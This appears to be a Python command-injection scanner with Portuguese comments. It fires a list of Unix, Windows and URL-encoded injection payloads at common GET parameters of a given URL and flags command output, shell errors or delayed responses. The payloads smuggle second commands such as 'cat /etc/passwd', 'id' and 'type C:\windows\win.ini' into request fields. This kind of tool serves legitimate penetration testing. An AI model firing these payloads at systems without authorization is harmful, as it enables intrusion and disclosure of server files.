#!/usr/bin/env python3
"""
Command Injection Scanner
Testa vulnerabilidades de command injection (RCE)
"""

import requests
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin, quote, unquote
import re

class Colors:
    RESET = '\033[0m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'

class CommandInjectionScanner:
    def __init__(self, base_url, threads=10, timeout=10):
        """
        Inicializa o scanner de command injection
        
        Args:
            base_url: URL base
            threads: Número de threads
            timeout: Timeout para requisições
        """
        self.base_url = base_url.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.vulnerabilities = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Payloads de command injection
        self.setup_payloads()
    
    def setup_payloads(self):
        """Configura payloads de command injection"""
        # Unix/Linux payloads
        unix_payloads = [
            "; ls",
            "| ls",
            "&& ls",
            "|| ls",
            "`ls`",
            "$(ls)",
            "; id",
            "| id",
            "&& id",
            "`id`",
            "$(id)",
            "; whoami",
            "| whoami",
            "&& whoami",
            "; uname -a",
            "| uname -a",
            "&& uname -a",
            "; cat /etc/passwd",
            "| cat /etc/passwd",
            "&& cat /etc/passwd",
            "; sleep 5",
            "| sleep 5",
            "&& sleep 5",
            "; ping -c 3 127.0.0.1",
            "| ping -c 3 127.0.0.1",
            "&& ping -c 3 127.0.0.1",
        ]
        
        # Windows payloads
        windows_payloads = [
            "& dir",
            "| dir",
            "&& dir",
            "|| dir",
            "& whoami",
            "| whoami",
            "&& whoami",
            "& type C:\\windows\\win.ini",
            "| type C:\\windows\\win.ini",
            "&& type C:\\windows\\win.ini",
            "& ipconfig",
            "| ipconfig",
            "&& ipconfig",
            "& ping 127.0.0.1",
            "| ping 127.0.0.1",
            "&& ping 127.0.0.1",
            "& timeout /t 5",
            "| timeout /t 5",
            "&& timeout /t 5",
        ]
        
        # Encoded payloads
        encoded_payloads = [
            "%3b%20ls",
            "%7c%20ls",
            "%26%26%20ls",
            "%60ls%60",
            "%24%28ls%29",
        ]
        
        self.payloads = unix_payloads + windows_payloads + encoded_payloads
    
    def test_command_injection(self, url, param_name, payload, test_timeout=False):
        """Testa um payload de command injection"""
        try:
            # Primeiro, obtém resposta baseline (sem payload)
            baseline_url = f"{url}?{param_name}=test"
            try:
                baseline_response = self.session.get(baseline_url, timeout=self.timeout, allow_redirects=False)
                baseline_text = baseline_response.text.lower()
            except:
                baseline_text = ""
            
            # Testa com payload
            test_url = f"{url}?{param_name}={quote(payload)}"
            
            start_time = time.time()
            response = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
            elapsed = time.time() - start_time
            
            # Analisa resposta comparando com baseline
            result = self.analyze_response(response, payload, param_name, elapsed, test_timeout, baseline_text)
            
            if result:
                result['url'] = test_url
                return result
                
        except Exception as e:
            pass
        
        return None
    
    def analyze_response(self, response, payload, param_name, elapsed, test_timeout, baseline_text=""):
        """Analisa resposta para detectar command injection"""
        response_text = response.text.lower()
        response_headers = str(response.headers).lower()
        
        # Se a resposta é idêntica à baseline, não é vulnerável
        if baseline_text and response_text == baseline_text:
            return None
        
        # Indicadores de command injection (mais específicos)
        indicators = {
            'COMMAND_OUTPUT': [
                'uid=',
                'gid=',
                'groups=',
                'root:x:0:0',
                'daemon:x:1:1',
                'bin:x:2:2',
                'total ',
                'drwx',
                '-rw-',
                'directory of',
                'volume in drive',
                'volume serial number',
                'windows version',
                'microsoft windows',
            ],
            'ERROR_MESSAGES': [
                # Mais específicos - devem aparecer como mensagens de erro, não em HTML
                'sh: ',
                'sh: command',
                'bash: ',
                'bash: command',
                'cmd.exe',
                'command not found',
                'cannot find',
                'is not recognized',
                'system cannot find',
                'permission denied',
                'access denied',
            ],
            'SYSTEM_INFO': [
                # Removidos indicadores muito genéricos como 'linux', 'windows', 'kernel'
                # que podem aparecer em HTML normal
            ]
        }
        
        # Verifica indicadores - mas só se NÃO estiverem na baseline
        for vuln_type, patterns in indicators.items():
            for pattern in patterns:
                if pattern in response_text or pattern in response_headers:
                    # Verifica se não está na baseline
                    if baseline_text and pattern in baseline_text:
                        continue
                    # Verifica se é realmente uma mensagem de erro, não apenas texto em HTML
                    if vuln_type == 'ERROR_MESSAGES':
                        # Deve aparecer como mensagem de erro isolada, não em meio a HTML
                        if self.is_error_message(response_text, pattern):
                            return {
                                'type': vuln_type,
                                'severity': 'CRITICAL',
                                'param': param_name,
                                'payload': payload,
                                'status': response.status_code,
                                'evidence': pattern,
                                'response_time': elapsed
                            }
                    else:
                        return {
                            'type': vuln_type,
                            'severity': 'CRITICAL',
                            'param': param_name,
                            'payload': payload,
                            'status': response.status_code,
                            'evidence': pattern,
                            'response_time': elapsed
                        }
        
        # Time-based detection (para blind command injection)
        if test_timeout and ('sleep' in payload.lower() or 'timeout' in payload.lower() or 'ping' in payload.lower()):
            if elapsed > 3:  # Resposta demorou mais de 3 segundos
                return {
                    'type': 'TIME_BASED_COMMAND_INJECTION',
                    'severity': 'HIGH',
                    'param': param_name,
                    'payload': payload,
                    'status': response.status_code,
                    'evidence': f'Delayed response: {elapsed:.2f}s',
                    'response_time': elapsed
                }
        
        return None
    
    def is_error_message(self, response_text, pattern):
        """Verifica se o padrão é realmente uma mensagem de erro, não apenas texto em HTML"""
        # Verifica se está em contexto de erro (não em meio a HTML/JavaScript)
        import re
        
        # Procura por padrões como "sh: command not found" ou "bash: ls: command not found"
        error_patterns = [
            r'sh:\s+\w+:\s+',
            r'bash:\s+\w+:\s+',
            r'command\s+not\s+found',
            r'cannot\s+find',
            r'is\s+not\s+recognized',
        ]
        
        for error_pattern in error_patterns:
            if re.search(error_pattern, response_text):
                return True
        
        return False
    
    def scan_url(self, url, params=None):
        """Escaneia uma URL para command injection"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Escaneando: {url}")
        
        if not params:
            params = ['cmd', 'command', 'exec', 'execute', 'system', 'shell', 'run', 'ping', 'host']
        
        vulnerabilities = []
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            for param in params:
                for payload in self.payloads:
                    # Testa com timeout para detectar blind injection
                    future = executor.submit(self.test_command_injection, url, param, payload, test_timeout=True)
                    futures.append(future)
            
            for future in as_completed(futures):
                try:
                    result = future.result()
                    if result:
                        vulnerabilities.append(result)
                        print(f"{Colors.RED}[!]{Colors.RESET} Vulnerável: {result['type']} em {result['param']}")
                except Exception as e:
                    pass
        
        return vulnerabilities
    
    def scan(self, urls=None):
        """Executa scan de command injection"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Iniciando Command Injection Scan em: {self.base_url}")
        
        if not urls:
            urls = [self.base_url]
        
        all_vulnerabilities = []
        
        for url in urls:
            vulns = self.scan_url(url)
            all_vulnerabilities.extend(vulns)
        
        self.vulnerabilities = all_vulnerabilities
        
        print(f"{Colors.GREEN}[+]{Colors.RESET} Scan completo! {len(all_vulnerabilities)} vulnerabilidades encontradas")
        
        return all_vulnerabilities

def main():
    """Função principal para uso via CLI"""
    import argparse
    
    parser = argparse.ArgumentParser(description='Command Injection Scanner')
    parser.add_argument('url', help='URL para testar')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Número de threads')
    parser.add_argument('--timeout', type=int, default=10, help='Timeout em segundos')
    
    args = parser.parse_args()
    
    scanner = CommandInjectionScanner(args.url, threads=args.threads, timeout=args.timeout)
    vulnerabilities = scanner.scan()
    
    if vulnerabilities:
        print(f"\n{Colors.RED}[!]{Colors.RESET} VULNERABILIDADES ENCONTRADAS:")
        for vuln in vulnerabilities:
            print(f"  [{vuln['severity']}] {vuln['type']}")
            print(f"    Parâmetro: {vuln['param']}")
            print(f"    Payload: {vuln['payload']}")
            print(f"    Evidence: {vuln['evidence']}")
            print()

if __name__ == '__main__':
    main()

